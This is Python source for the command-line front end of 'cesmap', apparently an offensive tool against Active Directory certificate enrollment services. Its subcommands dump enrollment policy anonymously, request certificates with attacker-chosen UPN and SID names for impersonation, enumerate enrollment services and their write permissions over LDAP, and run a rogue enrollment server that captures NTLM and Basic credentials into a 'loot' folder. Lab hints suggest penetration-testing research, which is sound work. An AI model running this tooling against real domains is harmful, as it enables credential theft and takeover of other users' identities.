"""cesmap command line: policy, enroll, enum-ad, rogue-server."""

from __future__ import annotations

import argparse
import json
import os
import re

from cesmap import ad, csr, transport, wstep, xcep
from cesmap.soap import build_get_policies

EXIT_OK = 0
EXIT_ERROR = 1
EXIT_CHALLENGED = 3

OID_RE = re.compile(r"^\d+(?:\.\d+)+$")


def _log(message: str = "") -> None:
    print(message, flush=True)


def _add_auth(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("--auth", default="none", choices=["none", "basic", "wsse", "ntlm", "kerberos"])
    parser.add_argument("-u", "--username", default=None)
    parser.add_argument("-p", "--password", default=None)
    parser.add_argument("-d", "--domain", default="")
    parser.add_argument("--verify", action="store_true", help="verify the TLS certificate (lab CAs are self-signed)")
    parser.add_argument("--timeout", type=int, default=30)


def _auth_kwargs(args) -> dict:
    return {
        "auth": args.auth,
        "username": args.username,
        "password": args.password,
        "domain": args.domain,
        "timeout": args.timeout,
        "verify": args.verify,
    }


def _print_transport(response: transport.Response) -> None:
    _log("HTTP %d" % response.status)
    _log("auth schemes offered: %s" % (", ".join(response.auth_offered) or "none"))
    server = response.headers.get("Server") or response.headers.get("server")
    if server:
        _log("Server: %s" % server)


def cmd_policy(args) -> int:
    body, action = build_get_policies(
        args.url,
        last_update=args.last_update,
        username=args.username if args.auth == "wsse" else None,
        password=args.password if args.auth == "wsse" else None,
    )
    response = transport.post(args.url, body, action, **_auth_kwargs(args))
    _print_transport(response)

    if response.status == 401:
        _log("anonymous policy retrieval refused (401). Evidence recorded above.")
        return EXIT_CHALLENGED
    if not response.ok:
        _log("request failed, body follows")
        _log(response.body[:4000])
        return EXIT_ERROR

    try:
        policy = xcep.parse_get_policies_response(response.body)
    except ValueError as error:
        _log("could not parse GetPoliciesResponse: %s" % error)
        _log(response.body[:4000])
        return EXIT_ERROR

    if args.json:
        payload = {
            "policy_id": policy.policy_id,
            "friendly_name": policy.friendly_name,
            "next_update_hours": policy.next_update_hours,
            "cas": [
                {
                    "reference_id": ca.reference_id,
                    "enroll_permission": ca.enroll_permission,
                    "subject": ca.subject,
                    "uris": [
                        {
                            "auth": uri.auth_name,
                            "client_authentication": uri.client_authentication,
                            "priority": uri.priority,
                            "renewal_only": uri.renewal_only,
                            "uri": uri.uri,
                        }
                        for uri in ca.uris
                    ],
                }
                for ca in policy.cas
            ],
            "templates": [
                {
                    "name": template.common_name,
                    "oid": template.oid,
                    "enroll": template.enroll,
                    "auto_enroll": template.auto_enroll,
                    "validity_seconds": template.validity_seconds,
                    "minimal_key_length": template.minimal_key_length,
                    "subject_name_flags": template.subject_name_flags,
                    "enrollment_flags": template.enrollment_flags,
                }
                for template in policy.templates
            ],
        }
        _log(json.dumps(payload, indent=2))
    else:
        _log("")
        _log(xcep.format_report(policy))
    if args.raw:
        _log("")
        _log("--- raw response ---")
        _log(response.body)
    return EXIT_OK


def _load_csr(path: str) -> tuple[csr.CSR | None, bytes]:
    from cryptography import x509
    from cryptography.hazmat.primitives import serialization

    with open(path, "rb") as handle:
        blob = handle.read()
    if b"-----BEGIN" in blob:
        request = x509.load_pem_x509_csr(blob)
        return None, request.public_bytes(serialization.Encoding.DER)
    request = x509.load_der_x509_csr(blob)
    return None, request.public_bytes(serialization.Encoding.DER)


def _resolve_template(args) -> tuple[str | None, str | None]:
    """Return ``(name, oid)`` from the CLI and, if needed, the CEP policy."""
    name = None if args.template and OID_RE.match(args.template) else args.template
    oid = args.template_oid or (args.template if args.template and OID_RE.match(args.template) else None)
    if oid or not args.cep_url:
        return name, oid
    body, action = build_get_policies(
        args.cep_url,
        username=args.username if args.auth == "wsse" else None,
        password=args.password if args.auth == "wsse" else None,
    )
    response = transport.post(args.cep_url, body, action, **_auth_kwargs(args))
    if not response.ok:
        _log("template OID lookup via CEP failed with HTTP %d" % response.status)
        return name, None
    policy = xcep.parse_get_policies_response(response.body)
    template = policy.template_by_name(name or "")
    if template and template.oid:
        _log("resolved template %s to OID %s from the CEP policy" % (name, template.oid))
        return name, template.oid
    _log("template %s is not in the CEP policy; sending the name only" % name)
    return name, None


def cmd_enroll(args) -> int:
    template_name, template_oid = _resolve_template(args)

    built: csr.CSR | None = None
    if args.csr:
        built, der = _load_csr(args.csr)
        if built is None and args.out.endswith(".pfx"):
            _log("note: --csr carries no private key, writing PEM only")
    else:
        if not args.generate:
            _log("either --csr FILE or --generate is required")
            return EXIT_ERROR
        common_name = args.common_name
        if common_name is None and args.upn is None:
            common_name = args.template
        built = csr.build_csr(
            common_name=common_name,
            dns_names=args.dns or [],
            upn=args.upn,
            sid=args.sid,
            template_name=template_name,
            template_oid=template_oid,
            key_size=args.key_size,
        )
        der = built.der
        _log(
            "generated %d-bit key and PKCS#10 (template=%s oid=%s upn=%s sid=%s)"
            % (args.key_size, template_name or "-", template_oid or "-", args.upn or "-", args.sid or "-")
        )

    body, action = wstep.build_rst(
        der,
        args.url,
        username=args.username if args.auth == "wsse" else None,
        password=args.password if args.auth == "wsse" else None,
    )
    response = transport.post(args.url, body, action, **_auth_kwargs(args))
    _print_transport(response)
    result = wstep.parse_rstr(response.body, response.status)
    _log(result.summary())

    if result.state == wstep.ISSUE and result.certificate_pems:
        _log("issued certificates: %d" % len(result.certificate_pems))
        out = args.out
        if out.lower().endswith(".pfx") and built is not None:
            os.makedirs(os.path.dirname(os.path.abspath(out)), exist_ok=True)
            csr.write_pfx(built, result.certificate_pems, out, args.pfx_password)
            _log("wrote %s" % out)
        else:
            stem = out[:-4] if out.lower().endswith((".pfx", ".pem")) else out
            os.makedirs(os.path.dirname(os.path.abspath(stem)) or ".", exist_ok=True)
            for index, pem in enumerate(result.certificate_pems):
                suffix = "" if index == 0 else "-%d" % index
                path = "%s%s.pem" % (stem, suffix)
                with open(path, "wb") as handle:
                    handle.write(pem)
                _log("wrote %s" % path)
        return EXIT_OK

    if result.state == wstep.PENDING:
        _log("request is pending. RequestID=%s. Poll it with QueryTokenStatus (not implemented yet)" % result.request_id)
        return EXIT_OK
    if result.state == wstep.DENIED:
        _log("request denied. %s" % (result.message or ""))
        return EXIT_ERROR

    _log("unexpected response")
    if result.raw:
        _log(result.raw[:4000])
    return EXIT_ERROR


def cmd_enum_ad(args) -> int:
    try:
        connection = ad.LdapLive(
            args.dc_ip,
            username=args.username,
            password=args.password,
            domain=args.domain,
            use_ssl=args.ldaps,
            auth=args.auth if args.auth in ("ntlm", "kerberos") else "ntlm",
        )
    except Exception as error:
        _log("LDAP connection failed: %s" % error)
        return EXIT_ERROR
    try:
        result = ad.enum_ad(connection, connection.configuration_nc)
    finally:
        connection.close()

    if args.json:
        _log(
            json.dumps(
                {
                    "services": [
                        {
                            "dn": service.dn,
                            "name": service.name,
                            "dns_host_name": service.dns_host_name,
                            "ca_subject": service.ca_subject,
                            "templates": service.templates,
                            "servers": [
                                {
                                    "priority": server.priority,
                                    "auth": server.auth_name,
                                    "renewal_only": server.renewal_only,
                                    "key_based_renewal": server.key_based_renewal,
                                    "uri": server.uri,
                                }
                                for server in service.servers
                            ],
                            "writers": [{"trustee": trustee, "right": right} for trustee, right in service.writers],
                        }
                        for service in result.services
                    ],
                    "cep_urls": [{"dn": dn, "url": url} for dn, url in result.cep_urls],
                    "errors": result.errors,
                },
                indent=2,
            )
        )
    else:
        _log(ad.format_report(result))
    return EXIT_OK if not result.errors else EXIT_ERROR


def cmd_rogue_server(args) -> int:
    from cesmap.rogue import RogueServer

    host, _, port = args.listen.rpartition(":")
    server = RogueServer(
        host=host or "0.0.0.0",
        port=int(port or 443),
        certfile=args.cert,
        keyfile=args.key,
        policy_name=args.policy_name,
        ca_name=args.ca_name,
        ces_url=args.ces_url,
        output_dir=args.out,
        use_tls=not args.http,
    )
    _log("rogue CEP/CES listening on %s:%s (%s)" % (host, port, "http" if args.http else "https"))
    _log("policy name: %s" % args.policy_name)
    _log("CES URL advertised to clients: %s" % server.advertised_ces_url)
    _log("captures are written to %s" % args.out)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        _log("stopping")
    finally:
        server.server_close()
    return EXIT_OK


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="cesmap",
        description="CEP/CES enumerator, MS-XCEP client, MS-WSTEP enroller and rogue CES harness (T9, H15)",
    )
    sub = parser.add_subparsers(dest="command", required=True)

    policy = sub.add_parser("policy", help="MS-XCEP GetPolicies: anonymous disclosure and policy dump")
    policy.add_argument("--url", required=True)
    policy.add_argument("--last-update", default=None)
    policy.add_argument("--json", action="store_true")
    policy.add_argument("--raw", action="store_true", help="print the raw SOAP response")
    _add_auth(policy)
    policy.set_defaults(func=cmd_policy)

    enroll = sub.add_parser("enroll", help="MS-WSTEP RequestSecurityToken: request a certificate from a CES")
    enroll.add_argument("--url", required=True)
    enroll.add_argument("--template", required=True, help="template cn or template OID")
    enroll.add_argument("--template-oid", default=None)
    enroll.add_argument("--cep-url", default=None, help="CEP URL used to resolve the template OID")
    enroll.add_argument("--csr", default=None, help="PKCS#10 PEM or DER to submit")
    enroll.add_argument("--generate", action="store_true", help="generate a key and PKCS#10")
    enroll.add_argument("--upn", default=None, help="UPN to add as an otherName SAN")
    enroll.add_argument("--sid", default=None, help="SID for the strong-mapping URL SAN")
    enroll.add_argument("--dns", action="append", default=[], help="dNSName SAN (repeatable)")
    enroll.add_argument("--common-name", default=None)
    enroll.add_argument("--key-size", type=int, default=2048)
    enroll.add_argument("--out", default="loot/cert.pfx")
    enroll.add_argument("--pfx-password", default=None)
    _add_auth(enroll)
    enroll.set_defaults(func=cmd_enroll)

    enum = sub.add_parser("enum-ad", help="list pKIEnrollmentService objects, CES URLs and the write ACL (H15)")
    enum.add_argument("--dc-ip", required=True)
    enum.add_argument("-u", "--username", default=None)
    enum.add_argument("-p", "--password", default=None)
    enum.add_argument("-d", "--domain", default=None)
    enum.add_argument("--ldaps", action="store_true")
    enum.add_argument("--auth", default="ntlm", choices=["ntlm", "kerberos"])
    enum.add_argument("--json", action="store_true")
    enum.set_defaults(func=cmd_enum_ad)

    rogue = sub.add_parser("rogue-server", help="rogue CEP that captures NTLM/Basic authentication (H15)")
    rogue.add_argument("--listen", default="0.0.0.0:443")
    rogue.add_argument("--cert", default=None)
    rogue.add_argument("--key", default=None)
    rogue.add_argument("--http", action="store_true", help="serve plain HTTP instead of TLS")
    rogue.add_argument("--policy-name", default="Corp Enrollment Policy")
    rogue.add_argument("--ca-name", default="CORP-CA")
    rogue.add_argument("--ces-url", default=None, help="CES URL to advertise (default: this server)")
    rogue.add_argument("--out", default="loot/rogue")
    rogue.set_defaults(func=cmd_rogue_server)

    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        return args.func(args)
    except KeyboardInterrupt:
        return 130
    except Exception as error:
        _log("error: %s" % error)
        if os.environ.get("CESMAP_DEBUG"):
            raise
        return EXIT_ERROR
